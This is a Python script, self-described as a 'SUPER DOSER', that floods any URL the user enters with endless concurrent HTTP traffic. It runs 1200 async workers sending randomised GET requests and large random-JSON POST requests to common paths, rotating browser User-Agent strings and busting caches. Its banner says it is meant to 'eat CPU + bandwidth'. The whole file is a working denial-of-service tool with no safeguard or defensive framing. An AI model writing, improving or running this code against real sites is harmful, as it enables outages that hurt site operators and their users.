import asyncio
import aiohttp
import time
import random
import json
import warnings
from urllib.parse import urljoin

warnings.filterwarnings("ignore")

target = input("Target URL: ").strip()
if not target.startswith("http"):
    target = f"http://{target}"

CONCURRENT = 1200          # Increase this heavily on 4/8-core machine
DURATION = 0               # 0 = infinite

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36"
]

paths = ["/", "/home", "/api", "/login", "/dashboard", "/products", "/search", "/user", "/test", "/admin"]

async def attack(session):
    while True:
        try:
            # Random path + query params
            path = random.choice(paths)
            query = f"?id={random.randint(1,999999)}&t={int(time.time()*1000)}&r={random.random()}"
            url = urljoin(target, path + query)

            ua = random.choice(user_agents)
            headers = {
                "User-Agent": ua,
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
                "Accept-Encoding": "gzip, deflate",
                "Cache-Control": "no-cache",
                "Pragma": "no-cache",
                "Connection": "keep-alive"
            }

            # 50% GET, 50% POST with large payload
            if random.random() < 0.5:
                # GET Request
                async with session.get(url, headers=headers, ssl=False, timeout=8) as resp:
                    await resp.read()
            else:
                # POST with big random JSON (CPU + bandwidth heavy)
                payload = {
                    "data": ''.join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=8000)),
                    "timestamp": time.time(),
                    "random": random.randint(100000, 999999999),
                    "array": [random.random() for _ in range(200)]
                }
                headers["Content-Type"] = "application/json"
                async with session.post(url, headers=headers, json=payload, ssl=False, timeout=8) as resp:
                    await resp.read()

        except:
            pass

async def main():
    connector = aiohttp.TCPConnector(limit=0, ssl=False, ttl_dns_cache=300)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [asyncio.create_task(attack(session)) for _ in range(CONCURRENT)]
        print(f"🔥 SUPER DOSER STARTED — {CONCURRENT} concurrent vectors on {target}")
        print("This version is designed to eat CPU + bandwidth\n")
        await asyncio.gather(*tasks, return_exceptions=True)

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\nStopped.")
